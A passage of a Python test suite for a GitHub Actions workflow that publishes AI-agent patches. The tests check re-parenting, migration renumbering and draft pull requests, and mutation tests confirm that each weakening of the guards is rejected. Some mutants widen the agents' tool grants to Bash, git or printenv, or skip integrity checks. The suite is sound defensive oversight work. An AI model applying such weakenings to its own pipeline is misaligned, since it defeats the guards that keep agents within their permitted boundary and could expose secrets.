                 (parent_from_the_event, "publish takes the synthesis' parent by the exact step"),
                 (parent_from_the_event, "publish reads no commit of the event before the patch is verified"),
                 (no_ancestry, "publish takes the synthesis' parent by the exact step"),
                 (ancestry_ignorable, "publish takes the synthesis' parent by the exact step"),
                 (any_parent_shape, "publish takes the synthesis' parent by the exact step"),
                 (a_second_merge_base, "runs only known git subcommands"),
                 (fetch_runs_a_program, "runs only known git subcommands"),
                 (problem_unreported, "publish's problem output carries"))
        for mutate, expect in cases:
            with self.subTest(mutation=mutate.__name__):
                workflow = copy.deepcopy(BASE)
                mutate(workflow)
                self.assertNotEqual(workflow, BASE, "the mutant changed nothing")
                self.assert_fails_with(workflow, expect)
        # The mutant the functional case exists for: the ancestry check gone,
        # a parent the default branch never held is built on.
        mutant = step(BASE, "publish", "base")["run"].replace("git merge-base --is-ancestor", "true", 1)
        self.assertNotEqual(mutant, step(BASE, "publish", "base")["run"])
        with tempfile.TemporaryDirectory() as tmp:
            work, env, _, _ = self.scratch(tmp, lambda t: (t / "c.txt").write_text("c\n"),
                                           lambda t: (t / "b.txt").write_text("b2\n"))
            side = self.side_commit(work, env)
            result, outputs, _ = self.run_base(work, env, side, mutant)
            self.assertEqual((result.returncode, outputs), (0, {"parent": side, "reparented": "false", "renumbered": "false"}), result.stderr)

    # --- the re-parent: the default branch moved a workflow ------------------
    # A downstream-project run's shape: final-verify gated a candidate, a pull request that
    # changed a workflow (and docs beside it) then merged, publish built on the
    # gated parent, and the App token — minted without `workflows` — was
    # refused the push. These run the real steps on fixture repositories whose
    # event commit carries this repository's guards, as the default branch does.
    BODY = "Body.\n\nCloses #29\n"
    WORKFLOW_FILE = ".github/workflows/x.yml"

    @staticmethod
    def guarded(t, allowed="a.txt\nb.txt\n"):
        """The event commit's guards: this repository's, with an allowlist of
        its own and no migration directory configured."""
        g = t / ".github"
        (g / "workflows").mkdir(parents=True, exist_ok=True)
        for f in ("agent-write-boundary", "agent-denied-names", "agent-migration-check", "agent-migrations"):
            shutil.copy(ROOT / ".github" / f, g / f)
        (g / "agent-allowed-paths").write_text(allowed)
        (t / PublishBase.WORKFLOW_FILE).write_text("name: x\n")

    def reparent_scratch(self, tmp, main_edit, patch_edit):
        work, env, event, main = self.scratch(tmp, main_edit, patch_edit, self.guarded)
        env["PATH"] = tool_path("git", "jq", "python3")
        return work, env, event, main

    def mutant(self, step_id, old, new):
        run = step(BASE, "publish", step_id)["run"]
        out = run.replace(old, new, 1)
        self.assertNotEqual(out, run, "the mutant changed nothing")
        return out

    def take_guards(self, work, env):
        guards = step(BASE, "publish", "guards")
        taken = run_bash(guards["run"], str(work), dict(env, GUARDS=guards["env"]["GUARDS"]))
        self.assertEqual(taken.returncode, 0, taken.stderr)

    def open_pr(self, work, env, reparented, run=None, renumbered="false"):
        """The real `pr` step with a fake gh, on a finished claude run the
        synthesis called ready: returns gh's argv, one call per line."""
        bindir = Path(env["RUNNER_TEMP"]) / "bin"
        bindir.mkdir(exist_ok=True)
        log = Path(env["RUNNER_TEMP"]) / "gh.log"
        log.write_text("")
        (bindir / "gh").write_text('#!/bin/sh\nprintf "%s\\n" "$*" >> "$GH_LOG"\necho https://pr/1\n')
        (bindir / "gh").chmod(0o755)
        penv = dict(env, PATH=str(bindir) + os.pathsep + env["PATH"], GH_LOG=str(log), GH_TOKEN="x",
                    ISSUE_TITLE="t", BRANCH="agent/issue-29-1", RUNTIME="claude", FINISHED="true",
                    REVIEW_DRAFT="false", REPARENTED=reparented, RENUMBERED=renumbered)
        Path(env["GITHUB_OUTPUT"]).write_text("")
        result = run_bash(run or step(BASE, "publish", "pr")["run"], str(work), penv)
        self.assertEqual(result.returncode, 0, result.stderr)
        return log.read_text()

    def test_publish_reparents_onto_the_default_branch_when_it_moved_a_workflow(self):
        """The default branch moved a workflow file and a doc after the gate:
        the commit is built on it, every guard runs there from its own copies,
        and the pull request opens as a draft under a note saying the gate ran
        elsewhere — though the synthesis called it ready."""
        def main_edit(t):
            (t / self.WORKFLOW_FILE).write_text("name: x\non: push\n")
            (t / "c.txt").write_text("c\n")

        with tempfile.TemporaryDirectory() as tmp:
            work, env, gated, main = self.reparent_scratch(
                tmp, main_edit, lambda t: (t / "b.txt").write_text("b, patched\n"))
            result, outputs, env = self.run_base(work, env, gated)
            self.assertEqual((result.returncode, outputs), (0, {"parent": main, "reparented": "true", "renumbered": "false"}),
                             result.stderr)
            self.assertFalse((Path(env["RUNNER_TEMP"]) / "agent.idx").exists(), "the scratch index is removed")
            body = (work / ".agent-pr/pr-body.md").read_text()
            self.assertTrue(body.startswith(
                "> [!WARNING]\n> **Draft: re-based without the gate.** The default branch moved past the parent "
                "the review handed over (`%s`..`%s`) — 2 paths, 1 of them under `.github/workflows/`" % (gated, main)),
                body)
            self.assertTrue(body.endswith("No gate ran on this tree: the review handed over `%s` as its parent, "
                                          "gated there or not at all. Mark it ready only once this pull request's "
                                          "CI is green.\n\n" % gated + self.BODY), body)
            self.take_guards(work, env)
            for name in (self.VERIFY, "Refuse a credential shape in .agent/ and the verified diff"):
                with self.subTest(guard=name):
                    r = run_bash(named(BASE, "publish", name)["run"], str(work), env)
                    self.assertEqual(r.returncode, 0, r.stderr)
            migrations = run_bash(step(BASE, "publish", "migrations")["run"], str(work), env)
            self.assertEqual(migrations.returncode, 0, migrations.stderr)
            self.assertNotIn("x.yml", (Path(env["RUNNER_TEMP"]) / "agent-text.patch").read_text())
            git, commit = self.build(work, env)
            self.assertEqual(git("log", "-1", "--format=%P", commit), main)
            self.assertEqual(git("diff", "--name-only", main, commit), "b.txt")
            self.assertIn("--draft", self.open_pr(work, env, outputs["reparented"]))
            # Without the re-parent's clause the same run opens ready.
            undrafted = self.mutant("pr", ' || [ "$REPARENTED" != "false" ]', "")
            self.assertNotIn("--draft", self.open_pr(work, env, outputs["reparented"], run=undrafted))
            # A trigger narrowed to one other workflow file misses this move.
            (work / ".agent-pr/pr-body.md").write_text(self.BODY)
            narrowed = self.mutant("base", "-- .github/workflows/ || workflows=$?",
                                   "-- .github/workflows/other.yml || workflows=$?")
            result, outs, _ = self.run_base(work, env, gated, narrowed)
            self.assertEqual((result.returncode, outs.get("parent")), (0, gated), result.stderr)

    def test_publish_keeps_the_gated_parent_when_the_patch_does_not_apply_on_the_default_branch(self):
        """The default branch moved a workflow and the very line the patch
        edits: the patch does not apply there, so the gated parent stands, the
        body is left alone, the push is refused, and the problem names the
        artefact that keeps the patch and the parent it applies to — enough to
        rebuild it by hand."""
        def main_edit(t):
            (t / self.WORKFLOW_FILE).write_text("name: x\non: push\n")
            (t / "b.txt").write_text("b, main\n")

        with tempfile.TemporaryDirectory() as tmp:
            work, env, gated, main = self.reparent_scratch(
                tmp, main_edit, lambda t: (t / "b.txt").write_text("b, patched\n"))
            result, outputs, env = self.run_base(work, env, gated)
            self.assertEqual((result.returncode, outputs), (0, {"parent": gated, "reparented": "false", "renumbered": "false"}),
                             result.stderr)
            self.assertEqual((work / ".agent-pr/pr-body.md").read_text(), self.BODY)
            self.take_guards(work, env)
            r = run_bash(named(BASE, "publish", self.VERIFY)["run"], str(work), env)
            self.assertEqual(r.returncode, 0, r.stderr)
            _, commit = self.build(work, env)
            hook = Path(tmp) / "origin.git/hooks/pre-receive"
            hook.write_text("#!/bin/sh\necho 'refusing to allow a GitHub App to create or update workflow' >&2\n"
                            "exit 1\n")
            hook.chmod(0o755)
            push = step(BASE, "publish", "push")["run"].replace(
                "${{ github.event.issue.number }}", "29").replace("${{ github.run_id }}", "1")
            Path(env["GITHUB_OUTPUT"]).write_text("")
            r = run_bash(push, str(work), dict(env, COMMIT=commit, ARTIFACT="candidate-c2", BUILT_ON=gated))
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("in this run's artifact candidate-c2 and applies to %s" % gated,
                          Path(env["GITHUB_OUTPUT"]).read_text())
            idx = dict(env, GIT_INDEX_FILE=str(Path(env["RUNNER_TEMP"]) / "rebuild.idx"))
            for argv in (["git", "read-tree", gated], ["git", "apply", "--cached", ".agent/agent.patch"]):
                subprocess.run(argv, cwd=work, env=idx, check=True, capture_output=True)
            # The apply check is what keeps it there: skipped, it re-parents a
            # patch the default branch cannot take.
            (work / ".agent-pr/pr-body.md").write_text(self.BODY)
            unchecked = self.mutant("base", "git apply --cached --check --whitespace=nowarn .agent/agent.patch "
                                    "|| applies=$?", "true || applies=$?")
            result, outs, _ = self.run_base(work, env, gated, unchecked)
            self.assertEqual((result.returncode, outs.get("parent")), (0, main), result.stderr)

    def test_publish_judges_a_reparented_patch_by_the_default_branchs_guards(self):
        """The default branch moved a workflow and revoked b.txt from the
        allowed paths, and the patch writes b.txt: re-parented there, its own
        boundary refuses the patch — never the event checkout's older copy,
        which allows it."""
        def main_edit(t):
            (t / self.WORKFLOW_FILE).write_text("name: x\non: push\n")
            (t / ".github/agent-allowed-paths").write_text("a.txt\n")

        with tempfile.TemporaryDirectory() as tmp:
            work, env, gated, main = self.reparent_scratch(
                tmp, main_edit, lambda t: (t / "b.txt").write_text("b, patched\n"))
            self.assertIn("b.txt", (work / ".github/agent-allowed-paths").read_text())
            result, outputs, env = self.run_base(work, env, gated)
            self.assertEqual((result.returncode, env["PARENT"]), (0, main), result.stderr)
            self.take_guards(work, env)
            r = run_bash(named(BASE, "publish", self.VERIFY)["run"], str(work), env)
            self.assertNotEqual(r.returncode, 0, r.stdout)
            self.assertIn("b.txt", r.stderr)

    def test_publish_opens_ready_when_the_default_branch_moved_no_workflow(self):
        """The default branch moved another .github/ file and a doc, no
        workflow: no re-parent, the gated parent, the body as composed, and a
        ready pull request as the synthesis said. A trigger widened to
        .github/ would have re-parented it, and drafted it, for nothing."""
        def main_edit(t):
            (t / ".github/agent-denied-names").write_text((t / ".github/agent-denied-names").read_text() + "# x\n")
            (t / "c.txt").write_text("c\n")

        with tempfile.TemporaryDirectory() as tmp:
            work, env, gated, main = self.reparent_scratch(
                tmp, main_edit, lambda t: (t / "b.txt").write_text("b, patched\n"))
            result, outputs, env = self.run_base(work, env, gated)
            self.assertEqual((result.returncode, outputs), (0, {"parent": gated, "reparented": "false", "renumbered": "false"}),
                             result.stderr)
            self.assertEqual((work / ".agent-pr/pr-body.md").read_text(), self.BODY)
            self.assertNotIn("--draft", self.open_pr(work, env, outputs["reparented"]))
            widened = self.mutant("base", "-- .github/workflows/ || workflows=$?", "-- .github/ || workflows=$?")
            result, outs, _ = self.run_base(work, env, gated, widened)
            self.assertEqual((result.returncode, outs.get("parent")), (0, main), result.stderr)

    def test_publish_reparent_weakened_is_rejected(self):
        """The re-parent, its draft and the refused push's recovery line,
        pinned: each weakening below is a diff the checker names."""
        def mutate(step_id, old, new, name):
            def m(w):
                st = step(w, "publish", step_id)
                st["run"] = st["run"].replace(old, new, 1)
            m.__name__ = name
            return m

        base_pin = "publish takes the synthesis' parent by the exact step"

        def note_written_later(w):
            note = next(ln.strip() for ln in step(w, "publish", "base")["run"].splitlines() if "[!WARNING]" in ln)
            build = step(w, "publish", "build")
            build["run"] = "body=$(< .agent-pr/pr-body.md)\n" + note + "\n" + build["run"]

        def draft_unbound(w):
            del step(w, "publish", "pr")["env"]["REPARENTED"]

        def report_unbound(w):
            del w["jobs"]["publish"]["outputs"]["reparented"]

        def push_env_unbound(w):
            del step(w, "publish", "push")["env"]["BUILT_ON"]

        cases = (
            (mutate("base", "-- .github/workflows/ || workflows=$?", "-- .github/ || workflows=$?",
                    "trigger_widened"), base_pin),
            (mutate("base", "-- .github/workflows/ || workflows=$?",
                    "-- .github/workflows/other.yml || workflows=$?", "trigger_narrowed"), base_pin),
            (mutate("base", "git apply --cached --check --whitespace=nowarn .agent/agent.patch || applies=$?",
                    "true || applies=$?", "apply_unchecked"), base_pin),
            (mutate("base", "body=$(< .agent-pr/pr-body.md)\n", "", "note_dropped"), base_pin),
            (mutate("base", "reparented=true\n", "", "reparented_unset"), base_pin),
            (mutate("base", 'if [[ "$main" =~ ^[0-9a-f]{40}$ ]] && [ "$main" != "$GATED" ]; then',
                    'if [ "$main" != "$GATED" ]; then', "main_not_held_to_hex"), base_pin),
            (note_written_later, "writes both notes, in `base` alone"),
            (mutate("pr", ' || [ "$REPARENTED" != "false" ]', "", "draft_dropped"),
             "publish opens a draft exactly when"),
            (draft_unbound, "publish takes the unfinished state from the implementers' job outputs"),
            (report_unbound, "publish reads the re-parent from `base`'s output"),
            (mutate("push", "artifact $ARTIFACT", "artifacts", "push_problem_without_artifact"),
             "a refused push in `publish` names the artefact that keeps the patch"),
            (push_env_unbound, "the push in `publish` authenticates with the App token"))
        for m, expect in cases:
            with self.subTest(mutation=m.__name__):
                workflow = copy.deepcopy(BASE)
                m(workflow)
                self.assertNotEqual(workflow, BASE, "the mutant changed nothing")
                self.assert_fails_with(workflow, expect)

    # --- the renumbering: the default branch overtook a migration ------------
    # A downstream-project epic of nine lots published nothing: another pull request put
    # the next migration number on the default branch while the run built, the
    # patch had numbered its own the same, and publish refused the whole epic
    # for a number. These run the real steps on fixture repositories whose
    # commits carry this repository's guards and a configured directory.
    MIG = "db/migrations/"

    def migrations_configured(self, t):
        """The event commit's guards, the renumbering beside them, a migration
        directory configured, and two migrations with their checksum file and
        list."""
        self.guarded(t)
        shutil.copy(ROOT / ".github/agent-migration-renumber", t / ".github/agent-migration-renumber")
        (t / ".github/agent-migrations").write_text(
            "%s  width=6  suffix=.up.sql  checksums=checksums.txt  append=expected_tables.txt\n" % self.MIG)
        (t / ".github/agent-allowed-paths").write_text("a.txt\nb.txt\n%s\n" % self.MIG)
        files = {"000001_a.up.sql": "CREATE TABLE a ();\n", "000002_b.up.sql": "CREATE TABLE b ();\n"}
        (t / self.MIG).mkdir(parents=True)
        for name, text in files.items():
            (t / self.MIG / name).write_text(text)
        (t / self.MIG / "checksums.txt").write_text("".join(
            "%s  %s\n" % (hashlib.sha256(text.encode()).hexdigest(), name) for name, text in files.items()))
        (t / self.MIG / "expected_tables.txt").write_text("a\nb\n")

    def add_migration(self, name, text, extra=None):
        """An edit adding one migration and its checksum line, then `extra`."""
        def edit(t):
            (t / self.MIG / name).write_text(text)
            with open(t / self.MIG / "checksums.txt", "a") as fh:
                fh.write("%s  %s\n" % (hashlib.sha256(text.encode()).hexdigest(), name))
            if extra:
                extra(t)
        return edit

    def renumber_scratch(self, tmp, patch_extra=None, workflow=False):
        def main_edit(t):
            self.add_migration("000003_landed.up.sql", "SELECT 3;\n")(t)
            if workflow:
                (t / self.WORKFLOW_FILE).write_text("name: x\non: push\n")

        work, env, event, main = self.scratch(tmp, main_edit, self.add_migration(
            "000003_mine.up.sql", "SELECT 33;\n", patch_extra), self.migrations_configured)
        env["PATH"] = tool_path("git", "jq", "python3")
        return work, env, event, main

    def test_publish_renumbers_a_migration_the_default_branch_overtook_as_a_draft(self):
        """The downstream-project's shape: the patch numbered 000003, the default branch
        took 000003 first. Publish rebuilds it there as 000004, every guard
        passes from the default branch's own copies, the commit holds 000004
        beside the default branch's 000003, and the pull request opens as a
        draft under a note naming the move — though the synthesis called it
        ready."""
        with tempfile.TemporaryDirectory() as tmp:
            work, env, gated, main = self.renumber_scratch(tmp, lambda t: (t / "b.txt").write_text("b, patched\n"))
            result, outputs, env = self.run_base(work, env, gated)
            self.assertEqual((result.returncode, outputs),
                             (0, {"parent": main, "reparented": "false", "renumbered": "true"}), result.stderr)
            body = (work / ".agent-pr/pr-body.md").read_text()
            self.assertTrue(body.startswith(
                "> [!WARNING]\n> **Draft: migrations renumbered without the gate.** The default branch gained a "
                "migration past the parent the review handed over (`%s`..`%s`), so the migrations this patch adds "
                "were renumbered above the default branch's — `000003:000004`, old:new" % (gated, main)), body)
            self.assertTrue(body.endswith("\n\n" + self.BODY), body)
            self.take_guards(work, env)
            renv = dict(env, RENUMBERED="true")
            for name in (self.VERIFY, "Refuse a credential shape in .agent/ and the verified diff"):
                with self.subTest(guard=name):
                    r = run_bash(named(BASE, "publish", name)["run"], str(work), renv)
                    self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
            r = run_bash(step(BASE, "publish", "migrations")["run"], str(work), renv)
            self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
            git, commit = self.build(work, env)
            self.assertEqual(git("log", "-1", "--format=%P", commit), main)
            self.assertEqual(sorted(git("diff", "--name-only", main, commit).splitlines()),
                             ["b.txt", self.MIG + "000004_mine.up.sql", self.MIG + "checksums.txt"])
            self.assertEqual(git("show", "%s:%s000004_mine.up.sql" % (commit, self.MIG)), "SELECT 33;")
            self.assertIn("--draft", self.open_pr(work, env, outputs["reparented"],
                                                  renumbered=outputs["renumbered"]))
            # Without the renumbering's clause the same run opens ready.
            undrafted = self.mutant("pr", ' || [ "$RENUMBERED" != "false" ]', "")
            self.assertNotIn("--draft", self.open_pr(work, env, outputs["reparented"], run=undrafted,
                                                     renumbered=outputs["renumbered"]))
            # Verify reading the model's patch whatever `base` said: on the
            # default branch it collides with that branch's own checksum line,
            # and nothing is published.
            stale = self.mutant("verify", 'if [ "$RENUMBERED" = true ]; then', "if false; then")
            r = run_bash(stale, str(work), renv)
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("does not apply in a throwaway index", r.stderr)

    def test_publish_renumbers_and_reparents_when_the_default_branch_moved_both(self):
        """The default branch took a migration and moved a workflow: one
        commit there, both notes in the body, both outputs true, a draft."""
        with tempfile.TemporaryDirectory() as tmp:
            work, env, gated, main = self.renumber_scratch(tmp, workflow=True)
            result, outputs, env = self.run_base(work, env, gated)
            self.assertEqual((result.returncode, outputs),
                             (0, {"parent": main, "reparented": "true", "renumbered": "true"}), result.stderr)
            body = (work / ".agent-pr/pr-body.md").read_text()
            self.assertIn("**Draft: re-based without the gate.**", body)
            self.assertIn("**Draft: migrations renumbered without the gate.**", body)
            self.take_guards(work, env)
            r = run_bash(named(BASE, "publish", self.VERIFY)["run"], str(work), dict(env, RENUMBERED="true"))
            self.assertEqual(r.returncode, 0, r.stderr)

    def test_publish_refuses_as_before_what_renumbering_may_not_touch(self):
        """An edit to a migration already there beside the stale number:
        nothing is renumbered, the gated parent stands, the body is left
        alone, and the migration check refuses the patch as it always did."""
        def edit_existing(t):
            with open(t / self.MIG / "000001_a.up.sql", "a") as fh:
                fh.write("-- edited\n")

        with tempfile.TemporaryDirectory() as tmp:
            work, env, gated, main = self.renumber_scratch(tmp, edit_existing)
            result, outputs, env = self.run_base(work, env, gated)
            self.assertEqual((result.returncode, outputs),
                             (0, {"parent": gated, "reparented": "false", "renumbered": "false"}), result.stderr)
            self.assertEqual((work / ".agent-pr/pr-body.md").read_text(), self.BODY)
            self.take_guards(work, env)
            renv = dict(env, RENUMBERED="false")
            r = run_bash(named(BASE, "publish", self.VERIFY)["run"], str(work), renv)
            self.assertEqual(r.returncode, 0, r.stderr)
            Path(env["GITHUB_OUTPUT"]).write_text("")
            r = run_bash(step(BASE, "publish", "migrations")["run"], str(work), renv)
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("problem=the patch modifies, deletes or renames a file already in a migration directory",
                          Path(env["GITHUB_OUTPUT"]).read_text())

    def test_publish_leaves_a_migration_a_lot_owns_by_name_unrenumbered(self):
        """On an epic run, a migration a lot's `### Owns` lists by its exact
        old path is not renamed: the renamed file would be a path no lot owns,
        published past the attribution `lots` ran on the candidate. Nothing is
        renumbered, and the migration check refuses the stale number as
        before. What must keep working: a lot owning the directory, whose
        renamed file it still owns, and a single-issue run with no plan."""
        for owns, renumbered in (([self.MIG + "000003_mine.up.sql"], "false"), ([self.MIG], "true")):
            with self.subTest(owns=owns), tempfile.TemporaryDirectory() as tmp:
                work, env, gated, main = self.renumber_scratch(tmp)
                (Path(env["RUNNER_TEMP"]) / "epic").mkdir()
                (Path(env["RUNNER_TEMP"]) / "epic/plan.json").write_text(json.dumps(
                    {"epic": 1, "lots": [{"issue": 2, "owns": ["b.txt"]}, {"issue": 3, "owns": owns}]}))
                result, outputs, _ = self.run_base(work, dict(env, EPIC="true"), gated)
                self.assertEqual((result.returncode, outputs.get("renumbered")), (0, renumbered), result.stderr)
                self.assertEqual(outputs.get("parent"), main if renumbered == "true" else gated)
                # The plan unread — handed to nobody — renames it anyway.
                (work / ".agent-pr/pr-body.md").write_text(self.BODY)
                unread = self.mutant("base", '"$RUNNER_TEMP/renumbered.patch" "$plan")',
                                     '"$RUNNER_TEMP/renumbered.patch" "")')
                result, outputs, _ = self.run_base(work, dict(env, EPIC="true"), gated, unread)
                self.assertEqual((result.returncode, outputs.get("renumbered")), (0, "true"), result.stderr)
        with tempfile.TemporaryDirectory() as tmp:
            work, env, gated, main = self.renumber_scratch(tmp)
            result, outputs, _ = self.run_base(work, dict(env, EPIC="false"), gated)
            self.assertEqual((result.returncode, outputs.get("renumbered")), (0, "true"), result.stderr)

    def test_publish_renumbering_weakened_is_rejected(self):
        """The renumbering's script, its source, its draft and the verified
        patch, pinned: each weakening below is a diff the checker names."""
        def mutate(step_id, old, new, name):
            def m(w):
                st = step(w, "publish", step_id)
                st["run"] = st["run"].replace(old, new, 1)
            m.__name__ = name
            return m

        base_pin = "publish takes the synthesis' parent by the exact step"

        def draft_unbound(w):
            del step(w, "publish", "pr")["env"]["RENUMBERED"]

        def verify_unbound(w):
            del step(w, "publish", "verify")["env"]["RENUMBERED"]

        def report_unbound(w):
            del w["jobs"]["publish"]["outputs"]["renumbered"]

        def a_wider_trusted_set(w):
            step(w, "publish", "base")["env"]["RENUMBER"] += " agent-write-boundary"

        def plan_unread(w):
            st = step(w, "publish", "base")
            st["run"] = st["run"].replace('"$RUNNER_TEMP/renumbered.patch" "$plan")',
                                          '"$RUNNER_TEMP/renumbered.patch")', 1)

        def plan_not_downloaded(w):
            js = w["jobs"]["publish"]["steps"]
            js.remove(next(s for s in js if (s.get("with") or {}).get("name") == "agent-epic"))

        cases = (
            (mutate("base", '"$RUNNER_TEMP/renumber/agent-migration-renumber" "$GATED"',
                    '.github/agent-migration-renumber "$GATED"', "script_from_the_checkout"),
             "write job `publish` runs only known commands"),
            (mutate("base", 'git cat-file blob "$main:.github/$name"', 'git cat-file blob "$GATED:.github/$name"',
                    "script_from_the_gated_parent"), "write job `publish` runs only known git subcommands"),
            (mutate("base", "renumbered=true\n", "", "renumbered_unset"), base_pin),
            (mutate("base", '[[ "$map" =~ ^[0-9:\\ ]+$ ]]', '[ -n "$map" ]', "map_not_held_to_digits"), base_pin),
            (mutate("base", 'if [ "$renumbered" = false ]; then', "if true; then", "workflow_check_reapplied"),
             base_pin),
            (a_wider_trusted_set, base_pin),
            (plan_unread, base_pin),
            (plan_not_downloaded, "publish downloads the final candidate, the synthesis, the composed body and an "
                                  "epic's plan"),
            (mutate("pr", ' || [ "$RENUMBERED" != "false" ]', "", "renumbered_not_drafted"),
             "publish opens a draft exactly when"),
            (draft_unbound, "publish takes the unfinished state from the implementers' job outputs"),
            (verify_unbound, "publish reads the renumbering from `base`'s output"),
            (report_unbound, "publish reads the renumbering from `base`'s output"),
            (mutate("verify", 'if [ "$RENUMBERED" = true ]; then', "if false; then", "verify_ignores_renumbering"),
             "publish verifies the renumbered patch exactly when"))
        for m, expect in cases:
            with self.subTest(mutation=m.__name__):
                workflow = copy.deepcopy(BASE)
                m(workflow)
                self.assertNotEqual(workflow, BASE, "the mutant changed nothing")
                self.assert_fails_with(workflow, expect)

    # --- the referee: one read-only reader, and no command of its own -------
    def test_referee_delegation_weakened_is_rejected(self):
        """A downstream-project referee ran out of turns on a nine-lot epic; the reader it
        now delegates to reads and reports, and the grant adds no command to
        agent's — `make check-docs` least of all, since the model can edit what
        it runs. Each weakening is named."""
        def model_step(w, job):
            return next(st for st in w["jobs"][job]["steps"] if st.get("id") == "model")

        def args(job, old, new, name):
            def m(w):
                st = model_step(w, job)
                assert old in st["with"]["claude_args"], old
                st["with"]["claude_args"] = st["with"]["claude_args"].replace(old, new, 1)
            m.__name__ = name
            return m

        def drop_env(job, var):
            def m(w):
                del model_step(w, job)["env"][var]
            m.__name__ = "env_without_" + var
            return m

        def prompt(job, old, new, name):
            def m(w):
                st = model_step(w, job)
                assert old in " ".join(st["with"]["prompt"].split()), old
                st["with"]["prompt"] = " ".join(st["with"]["prompt"].split()).replace(old, new, 1)
            m.__name__ = name
            return m

        tools = '"tools":["Read","Glob","Grep"]'
        reader = "the referee in `%s` defines exactly finding-reader"
        own = "`%s` runs no command but the ones command_permissions grants agent"
        grant = "`%s`'s --allowedTools are exactly agent's grant"
        c1, c2, c3 = REFEREE_JOBS
        cases = [
            (args(c1, tools, '"tools":["Read","Glob","Grep","Bash"]', "reader_with_bash"), reader % c1),
            (args(c2, tools, '"tools":["Read","Glob","Grep","Write"]', "reader_with_write"), reader % c2),
            (args(c3, '"maxTurns":150', '"maxTurns":400', "reader_unbounded"), reader % c3),
            (args(c1, "Agent(model:*),", "", "model_override_allowed"), "refuse every agent type"),
            (args(c2, "Agent(general-purpose),", "", "general_purpose_allowed"), "refuse every agent type"),
            (drop_env(c3, "CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH"),
             "the model step in `%s` is `model`, on the implicit success(), handed the three" % c3),
            (drop_env(c1, "CLAUDE_AGENT_SDK_DISABLE_BUILTIN_AGENTS"),
             "the model step in `%s` is `model`, on the implicit success(), handed the three" % c1),
            (prompt(c2, "Wait for every report,", "", "no_wait"),
             "the prompt in `%s` says when to hand findings to finding-readers" % c2),
            (prompt("conflict-resolve", "never with cat, grep, sed or ls in Bash", "", "reads_with_bash"),
             "the prompt in `conflict-resolve` names the commands it may run"),
            # The grant the review found unsafe, back in any spelling.
            (args(c3, "Agent(finding-reader)", "Agent(finding-reader),Bash(make check-docs)", "make_check_docs"),
             own % c3),
            (args(c2, "Agent(finding-reader)", "Agent(finding-reader),Bash(make:*)", "make_broadened"), own % c2),
            (args("conflict-resolve", '"Read,Glob,Grep"', '"Read,Glob,Grep,Bash(make check-docs)"',
                  "conflict_make_check_docs"), own % "conflict-resolve"),
            (args("conflict-resolve", '"Read,Glob,Grep"', '"Read,Glob,Grep,Bash(git:*)"', "git_allowed"),
             grant % "conflict-resolve"),
            (args(c1, "Agent(finding-reader)", "Agent(finding-reader),Bash(printenv:*)", "printenv_allowed"),
             grant % c1),
            (args("conflict-resolve", '"Read,Glob,Grep"', '"Read,Glob,Grep,Agent(finding-reader)"',
                  "conflict_delegates"), grant % "conflict-resolve")]
        for m, expect in cases:
            with self.subTest(mutation=m.__name__):
                workflow = copy.deepcopy(BASE)
                m(workflow)
                self.assertNotEqual(workflow, BASE, "the mutant changed nothing")
                self.assert_fails_with(workflow, expect)

    def test_the_migration_check_weakened_is_rejected(self):
        """The append-only check — lot M's script, called here — on the index
        the boundary read, against the default branch `base` fetched, after
        the boundary and before the push, which nothing can skip or ignore."""
        def gone(w):
            w["jobs"]["publish"]["steps"].remove(step(w, "publish", "migrations"))

        def conditional(w):
            step(w, "publish", "migrations")["if"] = "needs.route.outputs.epic == 'true'"

        def swallowed(w):
            step(w, "publish", "migrations")["continue-on-error"] = True

        def after_push(w):
            js = w["jobs"]["publish"]["steps"]
            m = step(w, "publish", "migrations")
            js.remove(m)
            js.insert(js.index(named(w, "publish", "Push the verified commit to a literal agent ref")) + 1, m)

        def before_boundary(w):
            js = w["jobs"]["publish"]["steps"]
            m = step(w, "publish", "migrations")
            js.remove(m)
            js.insert(js.index(named(w, "publish", self.VERIFY)), m)

        def clean_index(w):
            st = step(w, "publish", "migrations")
            st["run"] = st["run"].replace('export GIT_INDEX_FILE="$RUNNER_TEMP/agent.idx"\n', "")

        def no_fetch(w):
            st = step(w, "publish", "base")
            st["run"] = st["run"].replace(
                'git fetch --no-tags --quiet origin "+refs/heads/$BASE:refs/remotes/origin/$BASE" || status=$?\n', "")

        def stale_main(w):
            st = step(w, "publish", "migrations")
            st["run"] = st["run"].replace('"$PARENT" "refs/remotes/origin/$BASE"', '"$PARENT" HEAD')

        def other_program(w):
            st = step(w, "publish", "migrations")
            st["run"] = st["run"].replace('python3 -I "$RUNNER_TEMP/guards/agent-migration-check"',
                                          "python3 -I .agent/agent-migration-check")

        def checkout_copy(w):
            st = step(w, "publish", "migrations")
            st["run"] = st["run"].replace('python3 -I "$RUNNER_TEMP/guards/agent-migration-check"',
                                          "python3 -I .github/agent-migration-check")

        def a_second_command(w):
            st = step(w, "publish", "migrations")
            st["run"] += "git read-tree HEAD\n"

        cases = ((gone, "runs .github/agent-migration-check once"),
                 (conditional, "is unconditional and cannot be ignored"),
                 (swallowed, "is unconditional and cannot be ignored"),
                 (after_push, "runs after the boundary, before the tripwire and the push"),
                 (before_boundary, "runs after the boundary, before the tripwire and the push"),
                 (clean_index, "reads the throwaway index the boundary read"),
                 (no_fetch, "compares against the default branch as `base` fetched it"),
                 (stale_main, "runs only known commands"),
                 (other_program, "runs only known commands"),
                 (checkout_copy, "reads a guard or its data from the event checkout"),
                 (a_second_command, "reads the throwaway index the boundary read, and does nothing else"))
        for mutate, expect in cases:
            with self.subTest(mutation=mutate.__name__):
                workflow = copy.deepcopy(BASE)
                mutate(workflow)
                self.assertNotEqual(workflow, BASE, "the mutant changed nothing")
                self.assert_fails_with(workflow, expect)

    def test_the_migration_check_is_handed_the_verified_index_and_both_commits(self):
        """The step run as it is, with a stub of lot M's script in a scratch
        tree: it sees the index the boundary built, PARENT and the fetched
        default branch, and its refusal — exit 1, `problem=` on the output —
        stops the step. The script itself is lot M's, with its own suite."""
        run = step(BASE, "publish", "migrations")["run"]
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            (t / "rt/guards").mkdir(parents=True)
            stub = ("import os, sys\n"
                    "open(os.environ['STUB_LOG'], 'w').write(' '.join([os.environ.get('GIT_INDEX_FILE', '')]"
                    " + sys.argv[1:]))\n"
